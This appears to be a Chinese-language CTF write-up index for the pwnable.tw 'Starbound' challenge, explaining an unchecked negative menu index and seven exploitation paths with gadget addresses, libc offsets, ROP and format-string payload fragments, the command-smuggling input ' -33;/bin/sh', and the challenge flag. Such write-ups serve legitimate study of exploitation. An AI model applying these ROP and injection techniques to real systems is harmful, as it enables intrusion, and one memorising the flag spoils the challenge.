---
tags:
  - integer-overflow
  - stack-pivoting
  - rop
platform: pwnable.tw
points: 200
arch: i386
libc: glibc-2.23
relro: partial
canary: no
nx: yes
pie: no
references:
  - https://pwnable.tw/challenge/
description: "菜单跳转表中的负索引允许越界读取表外内容，从而触发栈迁移到用户输入上，执行 ROP 链。"
proof-of-concept: no
---

# Starbound — pwnable.tw (200 pts)

[← 返回 pwnable.tw 挑战索引](README.md)

> `nc chall.pwnable.tw 10202`
>
> Flag: `FLAG{st4r_st4r_st4r_b0und}`

## 挑战概览

一个 "Starbound" 太空主题游戏二进制（i386，No PIE，Partial RELRO，NX，No Canary），基于 glibc 2.23 构建。玩家通过编号主菜单（1–7）进行交互，菜单提供探索、战斗、物品栏、查看地图、设置和多人游戏等操作。设置菜单允许修改玩家名称和 IP 地址。主分派器使用 `strtol` 解析菜单选择，并在**函数指针表**中索引，**没有任何边界检查**。

```bash
checksec:
  Arch:     i386-32-little
  RELRO:    Partial RELRO        # GOT writable
  Stack:    No canary found
  NX:       NX enabled
  PIE:      No PIE (0x8048000)
```

## 关键内存布局（No PIE —— 地址固定）

| 地址 | 内容 |
|---------|---------|
| `0x08057F80` | `me` 结构体（全局玩家状态） |
| `0x080580C8` | `me.ip` —— IP 地址缓冲区 |
| `0x080580D0` | `me.name` —— 玩家名称缓冲区（4+ 字节） |
| `0x08058154` | 函数指针表（`cmds[]`）—— 对应菜单选项 1–7 的 7 个条目 |
| `0x0805509C` | `puts@GOT` |
| `0x08055050` | `__libc_start_main@GOT` |
| `0x08055054` | `read@GOT` |

位于 `0x08058154` 的函数指针表处于 `me` 结构体的**尾部**。位于 `0x080580D0` 的玩家名称缓冲区相对表基址的偏移为 `-0x84`（即 -33 个 dword）。

## 漏洞

### V1 — 函数指针表索引越界（主要漏洞，可利用）

**根本原因：** 主菜单分派器通过 `strtol()` 读取用户选择，并将其作为索引访问函数指针表，**没有任何边界检查**：

```asm
; main dispatch (0x0804A65D)
call    strtol          ; eax = user choice (signed)
call    DWORD PTR [eax*4 + 0x8058154]  ; NO bounds check on eax
```

由于 `eax` 可以是**任意有符号整数**（包括负数），攻击者可以让程序把**内存中任意 4 字节对齐的 dword** 当作函数指针来调用。

**关键索引：** 索引 **-33** 会让分派读取 `0x08058154 + (-33)*4 = 0x080580D0` —— 也就是**玩家名称缓冲区**。由于名称由用户通过设置菜单设置，这就实现了对**攻击者控制地址**的调用。

```text
cmds[-33] = *(0x080580D0) = name[0:4]
```

**影响：** 任意代码执行 —— 玩家名称的前 4 个字节会被当作函数指针调用。

### V2 — 通过大负索引泄露栈（可利用）

**根本原因：** 使用较大的负索引（例如 `-3118`）会让函数表查找指向栈区域。由于输入缓冲区也在栈上，`puts` 或菜单系统产生的输出就会泄露**栈地址**。

```python
# -3118 index leaks a stack pointer through puts output
io.send("-3118")
stack_leak = u32(io.recv(4))
```

**影响：** 泄露栈地址，从而实现精确的栈迁移或 ROP 链布局。

### V3 — 通过 `do_bye` Gadget 实现格式化字符串（可利用）

**根本原因：** 将 name 设置为地址 `0x08049C16`（`do_bye()` 内部的函数中段地址），会使分派落点变为：

```asm
; 0x08049C16 (inside do_bye)
mov     [esp], 1
call    __printf_chk    ; __printf_chk(1, input_buffer)
```

这会把**用户的输入缓冲区**变成 `__printf_chk` 的格式化字符串参数。

**影响：** 获得一个完全可控且**能够返回**的格式化字符串。通过在输入缓冲区中嵌入返回地址（例如 `MAIN_LOOP = 0x0804A664`），并将 `%s` 与嵌入的 GOT 指针配合使用，攻击者即可实现任意读，同时干净地返回主循环。

### V4 — Name 缓冲区溢出到设置结构体（使能条件）

名称读取函数（`readn`）最多读取固定数量的字节。位于 `0x080580D0` 的 name 缓冲区处于更大的 `me` 结构体内部。越过 name 写入可以覆盖其他结构体字段，不过主要用途只是放置那 4 字节的函数指针。

## 利用路径

所有解法都利用 V1（函数指针表越界），将玩家名称设置为受控值，然后输入索引 `-33`（或计算出的负索引）来调用它。它们在迁移、泄露和获取 shell 的策略上各有不同。

---

### 路径 A — 栈迁移 → ROP → 泄露 libc → `system("/bin/sh")`

**使用者：** 解法 100、184、1172、1290、1297、1303、1316、1351、1395、14605、18331 以及许多其他解法

**主流方法（约占解法的 80%）。**

1. **设置 name** 为栈迁移 gadget（例如 `add esp, 0x1c; ret`（位于 `0x08048e48`），或 `add esp, 0x10; pop; pop; pop; ret`（位于 `0x0804a171`））。

2. **发送 `-33` + 填充 + ROP 链**作为菜单输入。当分派器调用 `name[0:4]` 时，迁移 gadget 调整 `esp` 使其指向攻击者控制的输入缓冲区，从而落入 ROP 链中。

3. **ROP 链阶段 1 —— 泄露 libc：**
   ```python
   # Typical ROP: puts(GOT_entry) → return to main
   rop = p32(puts_plt) + p32(main) + p32(puts_got)
   ```
   泄露一个已解析的 libc 地址（通常是 `puts`、`read` 或 `__libc_start_main`）。

4. **ROP 链阶段 2 —— shell：**
   在已知 libc 基址的情况下重新进入 main：
   ```python
   rop = p32(system) + p32(0xdeadbeef) + p32(binsh_addr)
   ```
   调用 `system("/bin/sh")`。

**常用栈迁移 gadget：**

| 地址 | Gadget | 效果 |
|---------|--------|--------|
| `0x08048e48` | `add esp, 0x1c; ret` | 跳过 7 个 dword 进入输入 |
| `0x0804a171` | `add esp, 0x10; pop; pop; pop; ret` | 跳过 7 个 dword |
| `0x0804997E` | `add esp, 0x1c; ret`（备选） | 跳过 7 个 dword |
| `0x080498e8` | `add esp, 0x88; pop; pop; ret` | 大幅跳过 |
| `0x0804b36d` | `popal; ret` | 从栈上弹出所有寄存器 |
| `0x0804a5fe` | `add esp, 0x20; pop; pop; pop; ret` | 跳过 8 个 dword |

**常用 ROP gadget：**

| 地址 | Gadget |
|---------|--------|
| `0x08048939` | `pop ebx; ret` |
| `0x080499ef` | `pop esi; ret` |
| `0x080494da` | `pop ebx; pop esi; pop edi; ret` |
| `0x080491ba` | `pop ebx; pop esi; pop edi; pop ebp; ret` |
| `0x08048c58` | `leave; ret` |
| `0x080491bc` | `pop ebp; ret` |

---

### 路径 B — 格式化字符串泄露 → One-Gadget Shell

**使用者：** exp.py（本仓库自带的利用脚本）

1. **设置 name** = `p32(0x08049C16)`（函数中段的 `do_bye` gadget）。

2. **发送格式化字符串载荷作为 `-33` 的输入：**
   ```python
   fmt = b"-33|" + p32(PUTS_GOT) + p32(MAIN_LOOP) + b"%p%p%p%p" + b"MARK" + b"%s"
   ```
   - `strtol("-33|...")` → 索引 -33 → 调用 `do_bye` gadget
   - 该 gadget 调用 `__printf_chk(1, input_buffer)` —— 一个格式化字符串
   - `%p%p%p%p` 消耗可变参数 1–4，随后 `%s` 解引用 `PUTS_GOT` → **libc 泄露**
   - 位于 input[8] 的 `MAIN_LOOP` 作为该 gadget 的 `add esp; ret` 的返回地址

3. **设置 name** = `p32(libc_base + one_gadget)`。

4. **发送 `-33` 并附带以 NUL 填充的输入** → 调用 `one_gadget` → shell。

**优点：** 无需多阶段 ROP，载荷更简单。**约束：** 该 one-gadget 要求 `[esp+0x2c]==NULL`。

---

### 路径 C — Open/Read/Write 读取 Flag（无需 libc）

**使用者：** 解法 138、174、185、1727、16991

1. **设置 name** = 迁移 gadget + `"/home/starbound/flag\0"`。

2. **ROP 链**仅使用二进制自身的 PLT 桩（不使用 libc）：
   ```python
   rop  = p32(open_plt)  + p32(pppr) + p32(flag_str_addr) + p32(0) + p32(0)
   rop += p32(read_plt)  + p32(pppr) + p32(3) + p32(bss_buf) + p32(0x100)
   rop += p32(write_plt) + p32(pppr) + p32(1) + p32(bss_buf) + p32(0x100)
   ```
   打开 flag 文件，将其内容读入 BSS，然后写到 stdout。

**优点：** 确定性强 —— 无需泄露 libc，也不依赖 ASLR。第一次尝试即可成功。

---

### 路径 D — 泄露栈指针 → 计算索引 → 直接调用

**使用者：** 解法 1763、18324、10840

1. 使用较大的负索引（例如 `-3118` 或 `puts@GOT` 对应的索引）**泄露栈地址**，这类索引会使输出中包含栈数据。

2. **计算精确索引**，使分派表的查找指向**栈上攻击者的输入**，其中包含目标函数地址。

3. **直接调用**栈上放置的载荷（例如放在输入中的 `system` 地址）。

**变体（18324）：** 通过发送带索引 `-10` 的超长输入，同时泄露栈和 libc。随后计算一个指向输入缓冲区自身的索引，在其中放置 `system`，并在输入末尾追加 `;/bin/sh\0`（因为该输入同时充当 `strtol` 的参数和 `system` 的参数）。

---

### 路径 E — GOT 覆盖 → `strtol` → `system`

**使用者：** 解法 1316

1. 通过 ROP **泄露 libc**（利用 puts 的 GOT 条目）。
2. **使用 `read` 将 `strtol@GOT` 覆盖为 `system`**。
3. **发送 `/bin/sh\0`** 作为下一次菜单输入 → `strtol("/bin/sh")` 变为 `system("/bin/sh")`。

---

### 路径 F — Syscall ROP（无需 libc，也无需 `system`）

**使用者：** 解法 1324

1. 从 GOT **泄露 `read` 地址**。计算 `int 0x80` syscall gadget，位于 `read + 0x1c`。
2. 使用 `xchg eax, ebx` / `xchg eax, ecx` / `xchg eax, edx` gadget **设置寄存器**，为 `execve("/bin/sh", NULL, NULL)`（系统调用号 11）做准备。
3. **设置 name** 为 迁移 gadget + `"/bin/sh\0"`。
4. **覆写 `exit@GOT`** 为 `int 0x80` 地址（通过 `read`），然后调用 `exit@PLT` → 触发 `execve`。

**优点：** 完全不需要知道 libc 版本。

---

### 路径 G — `system(" -33;/bin/sh")`（极简）

**使用者：** 解法 18324（较简单的变体）

1. **设置 name** = `p32(puts_plt)`，索引 `-33` → 通过 `puts(input_buffer)` 泄露 libc。
2. **设置 name** = `p32(system)`。
3. **发送 ` -33;/bin/sh\0`** —— `strtol` 会解析 `-33`（忽略前导空格），分派到 `system`，而 `system` 收到完整字符串 ` -33;/bin/sh`，在分号后执行 `/bin/sh`。

**优点：** 极其优雅 —— 同一个输入字符串既是分派触发器，又是 shell 命令。

## 利用原语汇总

| 原语 | 来源 | 可靠性 |
|-----------|--------|-------------|
| 任意函数调用 | V1：通过索引 -33 使用 name[0:4] | 确定性 |
| 栈迁移到输入 | V1 + name 中的 gadget | 确定性 |
| 通过 puts/write ROP 泄露 libc | 栈迁移 + GOT 读取 | 确定性 |
| 通过格式化字符串泄露 libc | V3：`do_bye` 函数中段 gadget | 确定性 |
| 栈地址泄露 | V2：大负索引 | 确定性 |
| ORW 读取 flag（无需 libc） | 仅使用 PLT 桩的 ROP | 确定性 |
| 代码执行 | `system`/one-gadget/`execve` syscall | 确定性 |

## 偏移（远程 libc：Ubuntu GLIBC 2.23-0ubuntu10，i386）

```python
puts              = 0x5fca0
__libc_start_main = 0x18540
system            = 0x3ada0
read              = 0xd5980
"/bin/sh"         = 0x15b82b
one_gadget        = 0x3ac5e   # execve("/bin/sh", esp+0x2c, environ)
```

## 解法文章

| 文件 | 主要路径 | 关键技术 | 备注 |
|------|-------------|---------------|-------|
| `100.md` | A | 栈迁移 → `puts` 泄露 → `read` GOT 覆盖 → `system` | 两阶段 ROP |
| `138.md` | C | 栈迁移 → ORW 读取 flag | Ruby；无需 libc |
| `174.md` | C | `add esp, 0x1c` 迁移 → open/read/write 读取 flag | 极简、干净 |
| `184.md` | A | `add esp, 0x28` 迁移 → 泄露 `__libc_start_main` → `system` | 通过 `leave;ret` 将栈迁移到 BSS |
| `185.md` | C | `popal;ret` 迁移 → open/read/write 读取 flag | 使用 `popal` gadget |
| `1006.md` | A | 栈迁移 → `puts` 泄露 → 重新进入 main → `system` | 两阶段，在 name 中设置 `/bin/bash` |
| `1172.md` | A | `add esp, 0x1c` → `puts` 泄露 → GOT 覆盖 `strtol` → `system` | |
| `1290.md` | A | `puts` 泄露 → `read` GOT 覆盖 → `puts("/bin/sh")` 充当 system | |
| `1297.md` | A | 使用 `pop esi;ret` → `call esi` gadget 链 | 独特的调用约定思路 |
| `1303.md` | E | `puts` 泄露 → `read` 覆盖 `strtol@GOT` → `system` | GOT 覆盖 |
| `1316.md` | E | 用 DynELF 解析 `system` → GOT 覆盖 | 最复杂；使用 DynELF |
| `1324.md` | F | 泄露 `read` → 计算 `int 0x80` → `execve` syscall ROP | 无需 libc 版本 |
| `1351.md` | A | `puts` 泄露 → 通过 `leave;ret` 将栈迁移到 BSS → `system` | |
| `1395.md` | A | `write` 泄露 → 两阶段 ROP → `system("/bin/sh")` | |
| `1727.md` | C | `add esp, 0x1c` 迁移 → ORW 读取 flag | 在 name 中写入明确的 flag 路径字符串 |
| `1763.md` | D | 通过 `-3118` 索引泄露栈 → 计算索引 → `system` | 栈地址暴力探测 |
| `1803.md` | A | Ruby；`add esp, 0x88` 迁移 → `puts` 泄露 → `system` | |
| `10840.md` | D | 泄露栈 → 计算指向输入的索引 → `system` | |
| `13019.md` | A | `add esp, 0x1c` 迁移 → `puts` 泄露 → syscall `execve` | 使用 `xchg` gadget 设置寄存器 |
| `14605.md` | A | `add esp, 0x1c` 迁移 → `puts` 泄露 → `system` | 干净的两阶段 |
| `16991.md` | C | `popal;ret` → open/read/write 读取 flag | 无需 libc |
| `17704.md` | A | ret2libc（先尝试了 ret2dlresolve） | |
| `18324.md` | D+G | 通过 `-10` 泄露栈+libc → `system(" -33;/bin/sh")` | 优雅的分号技巧 |
| `18331.md` | A | LibcSearcher → `puts` 泄露 → `system` | |

## 文件

| 文件 | 描述 |
|------|-------------|
| `exp.py` | 可用的利用脚本（路径 B：格式化字符串泄露 → one-gadget） |
| `desc.txt` | 题目描述 |
| `artifacts/starbound` | 原始题目二进制（i386，已 strip） |
| `solution/*.md` | 社区解法文章（120 篇） |
